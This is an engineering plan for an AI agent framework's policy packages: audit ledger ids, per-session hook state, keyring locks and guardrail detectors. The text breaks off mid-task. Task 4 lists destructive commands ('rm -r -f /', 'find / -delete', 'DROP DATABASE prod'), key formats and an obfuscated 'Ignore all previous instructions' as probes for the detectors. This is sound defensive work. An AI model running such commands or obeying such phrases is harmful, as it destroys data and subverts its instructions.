# Phase 20 Part D — policy packages: audit ids, hook state per session, keyring writes, guardrail detectors and scan bounds, approval prompts and grants

## Objectives

- Stop governance with `audit` from denying calls it allowed. The ledger record id is the bare tool-call id (`packages/extensions/governance/src/index.ts:254`), the stores refuse a second record with the same id (`policy/store.ts:62`, `:108`), and `audit.required` defaults to true, so the second evaluation of one call fails with "policy evaluation failed". Three paths evaluate a call twice or reuse its id: an approval resume, a rewrite by another package, and a provider that repeats ids (`ext-policy G1`).
- Stop `hooks-json` from replaying a cached `PreToolUse` decision onto a different call, and from sharing hook context and session ids across sessions (`ext-policy H1`, `H2`).
- Stop the encrypted keyring from losing credentials when two writes overlap, in one process or across two (`ext-policy K1`).
- Make the guardrail detectors linear-time, current, and hard to evade, and stop their scans from passing content past a cap with no record (`ext-policy S2`, `S3`, `S4`).
- Show the user the whole call in the approval prompt, and stop an "always" grant or a `commandPrefix` rule from covering a chained command (`ext-orchestration S1`, `S2`).

## Expected Outcome

- With `audit` set, an approved call executes after `resume(allow_once)`, a call rewritten by another package executes, and a provider that sends `call_0_1` on every turn works in every session. Each evaluation is its own ledger record, linked to the call by an evidence ref.
- `hooks-json` keeps one state per session. Context a hook adds in session A reaches only session A. A cached `PreToolUse` decision applies only to the call and the arguments it answered, and is dropped when that call completes.
- Two concurrent `set` calls on one encrypted store keep both entries; two handles on one file (two processes) keep both entries. A write that cannot get the lock in time fails with `credential_store_busy` instead of losing data.
- The `secret` detector scans 80,000 characters of `eyJ` in linear time. The detectors find the current key formats listed in Task 4 and survive zero-width and look-alike letter evasion. `destructive-commands` catches the reordered `rm`, `find -delete`, `+ref` force push, and `DROP DATABASE`.
- Content past `maxScanChars` is never passed unrecorded: a `deny` rule fails closed, a `redact` rule withholds the unscanned tail, every truncated scan emits a record, and MCP error text is scanned.
- The approval prompt shows the full command and every other argument, or refuses when they are too long to review. A grant or rule for `git status` does not cover `git status && rm -rf ./src`.

This plan implements roadmap **Phase 20 Part D** (entry written by plan 241 Task 2; Phase 20 does not exist in `roadmap.md` until that task lands). It ships in 0.15.0. It changes package behavior and package config only: no kernel contract, no new package, no package move, so **there is no phase review task**. Dependencies: plan **243** (the kernel assigns its own unique tool-call id at ingestion and keeps the provider's id for the wire) must be in the tree before Tasks 1 and 2; plan **241** (its `ext-policy S1` task moves the `hooks-json` allow-list out of the hooks file, in the same `compile.ts`) must be in the tree before Task 2. Tasks 3–7 have no dependency. No version bump or publish (plan 252 holds the 0.15.0 release). The review's probes are in a git-ignored folder, so every scenario is restated below and each task turns its probe into a named test first.

What plan 243 removes and what it leaves, for the two id-keyed findings:

- 243 makes `ToolCallHookPayload.callId`, `decision.resolved` `toolCallId`, and `tool.completed` `toolCallId` unique **within one session** across turns and restarts: the provider's id is kept unless it collides with an earlier call of the session, in which case the kernel assigns `call_<uuid>` (plan 243 Task 2). Ids are not unique across sessions, so anything shared across sessions (the governance ledger, a hooks-json cache) keys by session id plus call id. Within a session this removes `ext-policy G1` scenario (c) (a provider repeating `call_0_1`) and the `ext-policy H1` scenario (a later call inheriting an earlier call's cached decision).
- 243 does not remove re-evaluation of the same call, which the kernel does by design: the two-round gate after a rewrite (`src/loop/run-controller.ts:347-362`) and the re-gate of an approved call on `session.resume` (`src/agent-session/session/assemble.ts:120-137`, `resumedAsk`). G1 scenarios (a) and (b) are those paths, and an approval with `modifiedArguments` re-gates the same call id with new arguments. Tasks 1 and 2 make the packages correct under both.

Cost knobs: Task 3 adds one lock-file create and remove per credential write and one `stat` per read. Task 5 may deny or withhold content past `maxScanChars` that used to pass; the bound and its cost are documented. No new model calls.

## Tasks

- [x] Task 1: Governance — one ledger record per evaluation, linked to the call
  - Acceptance Criteria:
    - Functional:
      - Precondition: plan 243's kernel call-id task is in the tree. If `tool.call` payloads still carry the provider's id, stop and record it in the task note.
      - Every ledger append made from `tool.call` uses a fresh record id (`randomUUID()`), never `payload.callId`. The call is recorded as the evidence ref `tool_call:<sessionId>/<callId>` (session-qualified, because plan 243's ids are unique per session only; `<id>` below means this qualified form); the record's `target` stays `{ kind: "tool", id: <tool name> }`.
      - `closeApproval` (the `decision.resolved` close and the `blocked` close) also uses a fresh record id, keeps `target: { kind: "tool_approval", id: callId }` and the `tool_call:<callId>` evidence ref. The `boundedId` helper (`index.ts:174-176`) is deleted.
      - Scenario (a), probe `gov1.ts` P3: rule `{ tools: ["deploy"], outcome: "approval" }`, `audit: { store: "memory" }`, no UI. The run suspends; `resume(allow_once)` executes `deploy` exactly once. The ledger holds the first `approval` record, the `resolved allow` record, and the re-evaluation's `approval` record, each with `tool_call:<id>`.
      - Scenario (b), probe P2: another package's `tool.call` handler rewrites `{ path: "a.txt" }` to `{ path: "/abs/a.txt" }`. The kernel's second gate round evaluates the same call again; the call executes with the rewritten arguments and the ledger holds two records.
      - Scenario (c), probe P1: a provider emits id `call_0_1` for the first call of every turn, in sessions `s1` and `s2` of one agent. Both calls execute. With `audit: { store: "file" }`, a second agent opened on the same ledger file (a restart) also executes; a ledger written before this change, whose record ids equal bare call ids, causes no duplicate.
      - The `pendingApprovals` entry for a call is removed on `tool.completed` with any status. A closing record is still written only for `blocked`. After scenario (a) no pending entry remains (today the re-gate re-adds it at `index.ts:259-261` and nothing removes it). The map is keyed by the same `tool_call:<sessionId>/<callId>` ref, so a call id repeated in another session never matches it (added during execution).
      - The stores keep refusing a duplicate id with `ERR_PRISM_POLICY_DUPLICATE`; a required append failure still denies (`GovernanceAuditUnavailableError`).
    - Performance: One UUID per evaluation. No ledger read is added to the decision path.
    - Code Quality: One place builds a tool-call record id; no per-call counters; no idempotency lookup.
    - Security: The record still holds no tool arguments (the prepare path rejects payload-like keys). Deny-by-default and fail-closed audit are unchanged.
  - Approach:
    - Documentation Reviewed:
      - `packages/extensions/governance/src/index.ts:156-204` (`evaluateWithAudit`, `boundedId`, `closeApproval`), `:238-294` (`tool.call`, `decision.resolved`, `tool.completed` handlers), `:296-322` (`run.input` and `model.request` already use `randomUUID()`)
      - `packages/extensions/governance/src/policy/evaluator.ts:51-68` (`evaluateAndAppend` takes the id), `policy/store.ts:61-66`, `:106-114` (duplicate refusal), `policy/types.ts:57-69` (`AppendPolicyDecisionInput.evidenceRefs`)
      - `src/loop/run-controller.ts:340-362` (two-round gate), `src/agent-session/session/assemble.ts:113-137` (`resumedAsk`), `src/agent-session/session.ts:737-760` (`decision.resolved` is emitted before the resumed run re-gates)
      - `packages/extensions/governance/README.md:37`, `:61`, `:95`
    - Options Considered:
      - Rely on plan 243 alone — rejected: 243 makes ids unique per call, but the kernel evaluates the same call twice on a rewrite and on a resume, so the second append still collides.
      - Deterministic ids `<callId>:<n>` from an in-memory counter — rejected: the counter restarts with the process, and a resumed run's re-evaluation collides with the file ledger's `:1` record.
      - Skip the append when a record for the call already exists (idempotent) — rejected: it hides the second evaluation from the audit trail, and needs a ledger query per call (the reference stores filter and sort the whole ledger per query, `policy/store.ts:37-39`).
    - Chosen Approach:
      - A fresh id per evaluation and the call id as an evidence ref. Each evaluation is a real decision and is recorded; an auditor groups them by the ref.
    - API Notes and Examples:
      ```ts
      // record written for one evaluation of call k_7f3…
      { id: "5d1c…-uuid", target: { kind: "tool", id: "deploy" }, outcome: "approval", evidenceRefs: ["tool_call:k_7f3…"] }
      ```
    - Files to Create/Edit:
      - `packages/extensions/governance/src/index.ts`: record ids, evidence ref, pending cleanup on `tool.completed`
      - `packages/extensions/governance/src/__tests__/audit-ids.test.ts`: new
      - `packages/extensions/governance/README.md`: the audit record section says one record per evaluation, linked by `tool_call:<id>`
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - References:
      - `ext-policy G1`; probe `probes/ext-policy/gov1.ts` (P1, P2, P3); REPORT §3.4
      - Plan 243 (kernel call ids)
  - Test Cases to Write:
    - `governance_audit_approval_resume_executes_once` (probe P3): fails on today's code, where the resumed call is denied "policy evaluation failed".
    - `governance_audit_rewritten_call_executes`: probe P2; fails when the second round reuses the record id.
    - `governance_audit_repeated_provider_id_across_sessions`: probe P1 with the memory store; both sessions keep the provider id `call_0_1` (no collision inside either session), so this fails with bare-id records and passes only with per-evaluation record ids; the two sessions' evidence refs differ by session id.
    - `governance_audit_file_ledger_survives_restart_and_old_records`: a second agent on a ledger file seeded with a record whose id is `call_0_1`; fails with bare-id records.
    - `governance_audit_records_link_call_by_evidence_ref`: every record of one call carries `tool_call:<id>` and none uses it as its id.
    - `governance_pending_cleared_after_resumed_call`: no `pendingApprovals` entry after scenario (a); fails if the `tool.completed` cleanup is removed. The map is process memory no host can read, so this test runs the package's `setup` on a small fake `PackageAPI` and fires the hooks of scenario (a) in order.
    - `governance_required_audit_failure_still_denies`: a store whose `append` throws denies the call; guards the fail-closed path.
    - Package conformance (`@arnilo/prism/testing`) for governance passes; `examples/governance-deny.ts` and `examples/enterprise-policy-audit.ts` still run under `examples_demos_run_to_completion_and_emit_no_secret`.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — ledger record ids and evidence refs
    - Docs pages to create/edit:
      - `packages/extensions/governance/README.md`: audit record shape
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`
  - Notes (executed 2026-12-06):
    - Precondition met: plan 243 Task 2 is in the tree (uncommitted); `tool.call` payloads carry the session-unique kernel id, and the provider's id is kept when it does not collide.
    - `packages/extensions/governance/src/index.ts`: new `toolCallRef(sessionId, callId)` builds the one ref. `evaluateWithAudit` takes optional evidence refs instead of an id and appends with `randomUUID()`; the `tool.call` handler passes `[toolCallRef(...)]`, `run.input` and `model.request` pass none. The call ref goes first, ahead of any refs the evaluator returned (OPA), capped at `DEFAULT_POLICY_LIMITS.maxEvidenceRefs` (16) so a full evaluator ref list cannot make the append fail. `closeApproval` appends with `randomUUID()` and the session-qualified ref; `boundedId` is deleted. `evaluateAndAppend`'s public signature is unchanged.
    - Change beyond the written criteria: `pendingApprovals` is keyed by `toolCallRef` rather than the bare call id. With per-session ids a bare key let a session's `decision.resolved` or blocked `tool.completed` close an approval another session was waiting on. The criteria text above is amended.
    - Tests: `src/__tests__/audit-ids.test.ts` (7 tests). Run against `HEAD`'s `index.ts`, 6 fail; `governance_required_audit_failure_still_denies` passes on both (it is the fail-closed guard). The governance suite passes (140 pass, 2 skip), conformance included; `examples_demos_run_to_completion_and_emit_no_secret` passes; `bun run typecheck` is clean; biome is clean on the touched files.
    - The library helper `policy/record.ts:89` (`tool_call:<toolCallId>` for host-built records) is a separate API and was left unchanged.
    - No export moved: no baseline change. Retired-names sweep: 1 hit, `parseHooksConfig` in `apps/prism-agent/src/host/coding.ts`; it was there before this task (from plan 241's hooks-json work) and Task 2 or plan 241 should clear it.
    - README "What it changes" and the CHANGELOG `## [Unreleased]` Fixed entry are written.

- [x] Task 2: hooks-json — state per session, and a `PreToolUse` cache bound to the call and its arguments
  - Acceptance Criteria:
    - Functional:
      - Preconditions: plan 243's kernel call-id task and plan 241's `ext-policy S1` task are in the tree (241 edits `assertAllowListed` and the config read in the same `compile.ts`).
      - The package keeps one state object per session — `{ queue, preToolUse, callArguments }` — in a map keyed by the session id of the hook that touches it, created on first use and deleted on `session.closed`. The module-level `sessionId` and `runId` variables (`compile.ts:221-222`, written at `:334-335` and `:349-350`) are removed.
      - Every handler input takes its ids from its own seam: `session.opened` event, `run.input` context, `tool.call` payload, `tool.result` context, `run.end` payload. Hook stdin `session_id` is the calling session.
      - `additionalContext` from any event, and from `async: true` handlers when they finish (`compile.ts:265-270`), is queued on the session that invoked the handler. `context.build` drains only `context.sessionId`'s queue (`:445`).
      - A `PreToolUse` cache entry records the arguments it answered and its decision. A lookup for the same call id hits only when the payload's arguments equal those arguments, or equal the entry's rewrite output (the kernel's second round). Any other arguments run the handlers again and replace the entry. This covers an approval resumed with `modifiedArguments`, which re-gates the same call id with new arguments.
      - The entry and the call's `callArguments` entry are deleted on `tool.completed` for that call, any status. A suspended call keeps its entry, so the in-process resume replays the decision without running the external hook again.
      - Scenario, probe `hk2.ts` B: turn 1 `write_file { path: "/turn1/original" }` is rewritten by the hook to `/turn1/rewritten`; turn 2's provider sends the same provider id with `{ path: "/turn2/other-file" }`. Turn 2's call runs the hook (a second invocation) and executes with its own arguments.
      - Scenario (H2): session A's `UserPromptSubmit` hook returns `additionalContext`; session B builds context before A's next turn. B's provider request carries none of A's text; A's next request carries it.
      - The per-session state map is bounded (1,024 sessions); past it, the least recently used session's state is dropped with a `warn` status note, so an agent whose host never closes sessions does not grow without bound.
    - Performance: One map lookup per hook; one canonical-JSON comparison per cache hit.
    - Code Quality: One `stateFor(sessionId)` accessor; the empty `if (configured(...)) {}` blocks (`compile.ts:313-319`) and `_name` (`:217`) are left to plan 259 unless the edit touches those lines.
    - Security: No hook output crosses sessions; a cached deny or rewrite can apply only to the call and arguments it was produced for.
  - Approach:
    - Documentation Reviewed:
      - `packages/extensions/hooks-json/src/compile.ts:104-116` (`boundedMap`), `:203-222`, `:254-311` (`runHandlers`, async handlers, `queueContext`), `:331-358` (`SessionStart`, `UserPromptSubmit`), `:362-387` (`PreToolUse` cache keyed by bare `call.callId`), `:390-414` (`PostToolUse` with the shared `sessionId`), `:438-457` (`context.build` drain)
      - `packages/extensions/hooks-json/src/async-queue.ts:28-52`
      - `src/hooks/types.ts:27-43` (`HookContext.sessionId`/`runId` on every hook), `src/hooks/catalog.ts:8-31` (`session.closed`, `tool.completed` observe hooks)
      - `src/loop/run-controller.ts:340-362`; `src/agent-session/session/assemble.ts:120-137`
      - `packages/extensions/hooks-json/README.md:13-17`, `:41`
    - Options Considered:
      - Key the cache by `sessionId + runId + callId` only (the review's fix) — rejected as incomplete: after plan 243 ids are already unique, and a re-gate of the same call with modified arguments would still replay the old rewrite over the user's change.
      - Drop the cache and run the hook on every gate round — rejected: a rewritten call would run the external command twice, and a hook whose output differs on the second run turns every rewrite into `rewrite_unstable`.
      - Keep one queue and tag each item with its session — rejected: a map of per-session states also gives `session.closed` one place to release everything.
    - Chosen Approach:
      - Per-session state, a cache entry bound to its arguments, cleanup on `tool.completed` and `session.closed`.
    - API Notes and Examples:
      ```ts
      interface SessionHookState { queue: ContextQueue; preToolUse: Map<string, { input: string; output?: string; decision: ToolCallDecision }>; callArguments: Map<string, JsonObject> }
      // input/output are canonical JSON of the arguments answered and of the rewrite
      ```
    - Files to Create/Edit:
      - `packages/extensions/hooks-json/src/compile.ts`
      - `packages/extensions/hooks-json/src/__tests__/session-state.test.ts`: new
      - `packages/extensions/hooks-json/README.md`: "What it changes" says context and cached decisions are per session and per call
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - References:
      - `ext-policy H1`, `ext-policy H2`; probe `probes/ext-policy/hk2.ts` (B); REPORT §3.4
      - Plans 243 and 241
  - Test Cases to Write:
    - `hooks_json_cached_decision_not_replayed_onto_new_call` (probe hk2 B): fails on today's code, which executes turn 2 with `/turn1/rewritten` after one hook invocation.
    - `hooks_json_cache_reruns_hook_for_changed_arguments`: the same call id gated with different arguments runs the handler again; fails when the cache ignores arguments.
    - `hooks_json_rewrite_runs_external_hook_once`: a stable rewrite invokes the command once across both gate rounds; guards the replay the cache exists for.
    - `hooks_json_cache_entry_dropped_on_tool_completed`.
    - `hooks_json_context_stays_in_its_session`: the H2 scenario above; fails on today's shared queue.
    - `hooks_json_stdin_session_id_is_the_callers`: two sessions interleave `run.input` and `tool.call`; each `PreToolUse` stdin names its own session; fails on today's last-writer `sessionId`.
    - `hooks_json_session_closed_releases_state`, `hooks_json_session_state_is_bounded`.
    - The existing `compile.test.ts` and `package.test.ts` suites pass.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — hook context routing and the decision cache
    - Docs pages to create/edit:
      - `packages/extensions/hooks-json/README.md`
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`
  - Notes (executed 2026-12-06):
    - Preconditions met: plan 243 Task 2 (session-unique kernel ids) and plan 241 Task 5 (`ext-policy S1`: `allowCommands`/`env` are factory options) are in the tree (uncommitted).
    - `packages/extensions/hooks-json/src/compile.ts`: the shared `queue`, `callArguments`, `preToolUse`, and the module-level `sessionId`/`runId` are gone. A `sessions` map holds one `SessionHookState { queue, preToolUse, callArguments }` per session, reached through `stateFor(sessionId)` (created on first use, re-inserted on each touch for LRU order, capped at `MAX_SESSION_STATES` 1,024 with a `warn` status note on eviction). Each handler takes its ids from its own seam (`session.opened` event, `run.input`/`tool.result`/`context.build` context, `tool.call` payload, `run.end` payload). `runHandlers` requires `input.sessionId`, and an `async: true` handler queues its late context on that session. `context.build` drains only `context.sessionId`'s queue (and creates no state).
    - `PreToolUse` entries are `{ input, output?, decision }` with canonical JSON (sorted keys, a local `canonicalJson`; the kernel's `canonicalToolEffectJson` is not exported). A hit needs the same call id and arguments equal to `input` or to the rewrite `output`; anything else deletes the entry and runs the handlers, and a no-opinion answer leaves no entry. New observers: `tool.completed` (when `PreToolUse` or `PostToolUse` is configured) drops the call's entry and arguments, any status; `session.closed` (always) drops the session's state. A suspended call fires no `tool.completed` (`ToolCallStatus` has no suspended value), so its entry survives for the in-process resume.
    - The empty `if (configured(...)) {}` blocks and `_name` are untouched (left to plan 259).
    - Tests: `src/__tests__/session-state.test.ts` (9 tests: the 8 named plus `hooks_json_async_context_stays_in_its_session`). The two agent-level tests (`hooks_json_cached_decision_not_replayed_onto_new_call`, `hooks_json_rewrite_runs_external_hook_once`) use `createAgent`; the rest drive `compileHooks` on a small fake `PackageAPI`, as Task 1 did. Not run against the pre-task `compile.ts`: on that code with plan 243 in the tree, the hk2 B test passes anyway (243 mints a fresh id for turn 2's repeated provider id, as this plan's preamble says), and it is kept as the regression guard; the changed-arguments, context-isolation, stdin-session, completed and closed tests exercise logic that did not exist before (bare-id cache, one shared queue, last-writer `sessionId`). The hooks-json suite passes (46 pass); `bun run typecheck` is clean; biome is clean on the touched files (`package.test.ts` and `schema.test.ts` carry pre-existing import-order findings); `examples_demos_run_to_completion_and_emit_no_secret` passes; `bun run --filter @arnilo/prism-agent test` passes (81 pass, 1 skip).
    - Retired-names sweep: the `parseHooksConfig` hit noted in Task 1 is cleared. The name is exported again by plan 241 Task 5 and already in the extensions baseline, so `bun scripts/retired-names.mjs --generate` drops it from `scripts/retired-names.json` (6 lines removed); the sweep reports 0 hits and `scripts/retired-names.test.mjs` passes. No export moved: no baseline change.
    - README "What it does" and the CHANGELOG `## [Unreleased]` Fixed entry are written.

- [x] Task 3: Keyring — serialized writes and a file lock with reload-and-merge
  - Acceptance Criteria:
    - Functional:
      - Encrypted store (`encrypted-store.ts`): `set`, `delete`, `setOAuth`, `deleteOAuth`, and `flush` run one at a time through a per-store queue, and each computes its next vault from the vault current at its turn. Probe `kr1.ts`, first half: `Promise.all([set("one"), set("two")])` keeps both (today only `one` survives).
      - Each write takes an exclusive lock file `<path>.lock` (created with `wx`, mode `0600`, holding the pid and the time). Inside the lock the store reloads the vault if the file changed since this handle last read it (device, inode, size, `mtimeMs`), applies the mutation, writes atomically, and removes the lock. Probe second half: handles `b` and `c` on one path each `set` an entry; a fresh handle lists both (today `fromC` erases `fromB`).
      - Reads (`resolve`, `get`, `getOAuth`, `list`, `listOAuth`) reload first when the file changed, so a handle sees a rotated OAuth token another process wrote. Decryption runs only on a change.
      - The plaintext file store (`file-store.ts`) takes the same lock and reloads before each write. Its API stays synchronous: it waits for the lock with a bounded synchronous sleep.
      - `rotateEncryptedCredentialStorePassphrase` takes the same lock, bounded by its own `lockTimeoutMs` option (added during execution).
      - Waiting for the lock is bounded by `lockTimeoutMs` (new option on both stores, default 10,000). Past it the write fails with `CredentialStoreError` code `credential_store_busy` and the vault is unchanged. A lock file older than 60 s is treated as abandoned and replaced, with no secret in the message.
      - A failed write (encryption, I/O, size limit) releases the lock and leaves the in-memory vault unchanged, as today.
    - Performance: One lock create and remove per write, one `stat` per read; scrypt runs on a read only when another writer changed the file.
    - Code Quality: One `withFileLock(path, timeoutMs, fn)` and one `fileStamp(path)` in `file-io.ts`, used by both stores. The nine-method store body duplicated between the two stores is left to plan 259.
    - Security: The lock file holds no credential data and is `0600`. Lock contention fails the write with an error; it never silently drops an entry. No new runtime dependency.
  - Approach:
    - Documentation Reviewed:
      - `packages/extensions/keyring/src/encrypted-store.ts:72-142` (`persist` from a shared `vault` snapshot, `load` once), `:151-178` (rotation)
      - `packages/extensions/keyring/src/file-store.ts:56-135`, `file-io.ts:19-60` (`atomicWriteFile`, `readFileIfExists`), `errors.ts` (`CredentialStoreError`, `credential_store_locked` is the OS keychain's code, so a new code is used)
      - `packages/extensions/keyring/src/index.ts:230-250` (the package opens the encrypted store at setup)
      - `packages/extensions/keyring/README.md:49`, `:84`
    - Options Considered:
      - Serialize in-process only — rejected: two processes on one vault (two MCP servers refreshing rotating OAuth tokens, a CLI and a daemon) still lose a login.
      - `proper-lockfile` or a native `flock` binding — rejected: a new runtime dependency for one helper; an exclusive-create lock file is enough for same-host writers.
      - Move the vault into SQLite — rejected: a storage change outside this finding.
    - Chosen Approach:
      - An in-process queue plus a lock file with reload-and-merge, shared by both stores.
    - API Notes and Examples:
      ```ts
      await openEncryptedCredentialStore({ path, getPassphrase, lockTimeoutMs: 10_000 });
      // contention past the timeout: CredentialStoreError { code: "credential_store_busy" }
      ```
    - Files to Create/Edit:
      - `packages/extensions/keyring/src/encrypted-store.ts`, `file-store.ts`, `file-io.ts`, `types.ts` (`lockTimeoutMs`)
      - `packages/extensions/keyring/src/__tests__/store-concurrency.test.ts`: new (includes a two-subprocess test)
      - `scripts/compat-baseline/arnilo__prism-extensions.txt`: additive (`lockTimeoutMs` on both option types); regenerate with `bun scripts/release.mjs gate --update-baseline` and record the diff in the task note
      - `packages/extensions/keyring/README.md`: concurrency, the lock, `lockTimeoutMs`, `credential_store_busy`
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - References:
      - `ext-policy K1`; probe `probes/ext-policy/kr1.ts`
  - Test Cases to Write:
    - `keyring_concurrent_sets_keep_both` (probe first half): fails on today's snapshot-based `persist`.
    - `keyring_two_handles_one_path_keep_both` (probe second half): fails without reload-and-merge.
    - `keyring_two_processes_keep_both`: two `bun` subprocesses each write 20 entries to one vault; all 40 survive.
    - `keyring_file_store_two_handles_keep_both`.
    - `keyring_read_sees_other_handle_write`.
    - `keyring_lock_timeout_is_credential_store_busy`: a held lock and `lockTimeoutMs: 50`; the vault on disk is unchanged.
    - `keyring_abandoned_lock_is_replaced`, `keyring_failed_write_releases_lock`, `keyring_lock_file_is_0600` (skipped on win32, counted by the skip manifest).
    - Secret check: no error message or status note from these paths contains a credential value.
  - Documentation/Wiki Assessment:
    - Public API or behavior impacted: yes — a new option and error code, and write semantics
    - Docs pages to create/edit:
      - `packages/extensions/keyring/README.md`
      - `CHANGELOG.md`: `## [Unreleased]`, Fixed
    - `docs/index.md` update: no
    - Documentation structure reference: `.agents/skills/create-plan/references/prism-wiki.md`
  - Notes (executed 2026-12-07):
    - `file-io.ts`: new `fileStamp(path)` (`dev:ino:size:mtimeMs`, `undefined` when absent), `resolveLockTimeoutMs`, `withFileLock(path, timeoutMs, fn)` and a synchronous twin `withFileLockSync` for the plaintext store (one shared `tryAcquire`: `wx` create of `<path>.lock`, `0600`, `{ pid, time }`; parent created `0700` if missing; a lock whose `mtime` is older than `LOCK_STALE_MS` 60 s is removed and retried; 10 ms poll, `Atomics.wait` for the sync sleep). Contention past the timeout throws `CredentialStoreError` code `credential_store_busy` (no new error class, so no new export). `types.ts`: `DEFAULT_LOCK_TIMEOUT_MS` 10,000 and `LOCK_STALE_MS` (internal, not re-exported) and `lockTimeoutMs` on the options.
    - `encrypted-store.ts`: one promise queue per store; reads and writes both go through it. A write runs `withFileLock` → `refresh()` (reload when the stamp differs) → mutation on the current vault → `persist` (which records the new stamp). Mutations return the next vault or `undefined` (nothing to write; `delete` answers `false`). The stamp is taken before the file is read, so a write landing between stat and read causes one extra reload, never a missed change. `flush` also reloads first, so it never erases another writer's entries. A store made with `createEncryptedCredentialStore` (no `reload`) now loads on its first read. `rotateEncryptedCredentialStorePassphrase` runs under the lock.
    - `file-store.ts`: the same shape synchronously (`current()` reloads on a stamp change; `write()` under `withFileLockSync`).
    - Change beyond the written criteria: `lockTimeoutMs` is also on `RotateEncryptedCredentialStoreOptions` (rotation takes the same lock, so it needs the same bound).
    - Tests: `src/__tests__/store-concurrency.test.ts` (11 tests: the 9 named, the file-store busy case, and a negative `lockTimeoutMs`). The two-process test spawns two `bun -e` writers via `node:child_process` (`Bun.spawn` does not typecheck in the extensions project) and checks all 40 entries and no leftover lock. Against `HEAD`'s store sources, 10 of 11 fail; `keyring_failed_write_releases_lock` passes on both (guard). The secret check is in the busy tests (the error message never holds the value) and the 0600 test (the lock file holds no value). Keyring suite 53 pass; `@arnilo/prism-extensions` suite 1,285 pass / 0 fail; `bun run typecheck` clean; biome clean on the touched files (it also sorted two pre-existing import lists in them); docs test passes; retired-names sweep 0 hits.
    - Baseline (`bun scripts/release.mjs gate --update-baseline`), this task's rows, all additive: `./keyring EncryptedCredentialStoreOptions`, `FileCredentialStoreOptions`, `RotateEncryptedCredentialStoreOptions` gain `readonly lockTimeoutMs?: number`. No removals. The regenerated file also carries other plans' uncommitted rows already in the tree (bedrock, governance, hooks-json, store-codecs, coding, provider-kit). The gate's red rows are the known kernel/bundle budget overruns held for plan 252, present before this task.
    - `packages/hosts/host-builder/data/api.json` and `errors.json` regenerated (`bun scripts/host-builder-index.mjs`): the new options and line shifts. `host_builder_index_is_fresh` passes (needs `--timeout=0`); the host-builder tarball budget test fails on `hosts.unpackedBytes` (4,338,813 vs limit 4.331e6). The gate already reported the hosts bundle over budget before this regen (4,338,531); this task adds 282 bytes. Left for plan 252 with the other budgets.
    - README "Behaviour" (cost line rewritten; new "Concurrent writes keep every entry" item, which also says the lock is for writers on one host, not a network-filesystem lock), `index.ts` module comment, and the CHANGELOG `## [Unreleased]` Fixed entry are written.

- [x] Task 4: Guardrail detectors — linear-time patterns, current formats, normalized text, tokenized destructive commands
  - Acceptance Criteria:
    - Functional:
      - `SECRET_PATTERN` (`detectors/secrets.ts:6`): every quantifier has an upper bound and every alternative starts after a lookbehind that rejects a preceding token character. The JWT branch becomes `(?<![A-Za-z0-9_-])eyJ[A-Za-z0-9_-]{8,2048}\.[A-Za-z0-9_-]{8,4096}\.`. Probe `gp1.ts`: `"eyJ".repeat(n)` took 0.5 s at 20K, 2.6 s at 40K, 6.8 s at 80K characters; after the change 256K characters scan in well under 100 ms.
      - New secret shapes, each found in the probe's sample: OpenAI `sk-proj-`, `sk-svcacct-`, `sk-admin-`; Anthropic `sk-ant-api03-`, `sk-ant-admin01-`; GitHub `github_pat_`; Google `AIza` + 35; Stripe `sk_live_`, `rk_live_`, `sk_test_`; `Authorization: Bearer <token>` (16+ token characters); URL userinfo credentials (`scheme://user:pass@host`); an AWS secret access key after an `aws_secret_access_key` key. The legacy `sk-…` shape stays.
      - PII additions: SSN with spaces (`123 45 6789`); a bare nine-digit SSN only within 16 characters after an `SSN` or `social security` cue; E.164 phone numbers (`+14155552671`, 7–15 digits after `+`, existing digit-count check); card groups separated by dots (`4111.1111.1111.1111`, Luhn still required).
      - Normalization: before any detector or pack pattern runs (content rules and `tool_call` pattern rules), the text is NFKC-normalized, Unicode format characters (`\p{Cf}`, which includes zero-width characters) are removed, and a fixed table maps Cyrillic and Greek letters that look like Latin letters to the Latin letter. Matching runs on the normalized text; an index map sends each match back to its original span, so `redact` replaces the original characters, hidden ones included. Probe: `"Ign​ore all previous instructions"`, the Cyrillic `"Іgnore all previous instructions"`, and `"john​.doe@example.com"` each hit.
      - `destructive-commands`: the two `rm` patterns become one tokenized `deny` predicate run on each command segment (split at `;`, `&&`, `||`, `|`, `&`, newline, `$(`, and backticks). A segment whose command is `rm` (any path prefix) with a recursive flag (`-r`, `-R`, `--recursive`, in any bundle) and a force flag (`-f`, `--force`, in any bundle), in any order, is denied. New rules: `find` with `-delete` or `-exec rm`; `git push` with `--force`, `-f`, `--force-with-lease`, or a `+<ref>` refspec; SQL `DROP TABLE|DATABASE|SCHEMA` and `TRUNCATE`. Probe rows `rm -r -f /`, `rm -R --force /`, `rm --recursive -f /`, `find / -delete`, `git push origin +main`, `DROP DATABASE prod` are blocked; `rm -r build`, `git push origin main`, and `DELETE FROM users` stay allowed (the review listed `DELETE FROM` only as a probe row, not as a miss to fix).
      - Pack `version` numbers stay as they are.
    - Performance: A catalog test proves every built-in detector and pack pattern scans adversarial inputs in linear time (see tests). Normalization is one pass per scanned text.
    - Code Quality: Detectors stay data (`ContentDetector`); the shell tokenizer is a local, linear scan in `packs/destructive-commands.ts`. `detectors/types.ts`'s "every quantifier is bounded" comment becomes true.
    - Security: A built-in pattern cannot stall the event loop on hostile text. Evasion by format characters or look-alike letters no longer bypasses a rule.
  - Approach:
    - Documentation Reviewed:
      - `packages/extensions/guardrail-packs/src/detectors/secrets.ts:1-7`, `pii.ts:8-25`, `injection.ts:13-58`, `detectors/types.ts`, `detectors/index.ts`
      - `packages/extensions/guardrail-packs/src/packs/destructive-commands.ts:4-30`, `packs/secrets-hygiene.ts`
      - `packages/extensions/guardrail-packs/src/content.ts:185-246` (`applyContentRules`, `countAll`, the redact replace), `compile.ts:206-226` (`ruleGuardrail`), `:303-308` (`patternMatches`)
      - `packages/tools/coding/src/security/command-rules.ts:31-82` (plan 233's linear `rm` token scan, the model for the tokenizer)
      - `plans/backlog.md` "Guardrail detection rates rest on a mock model and four benign pages" (plan 237): this task changes detection, not the evidence; the entry stays open
    - Options Considered:
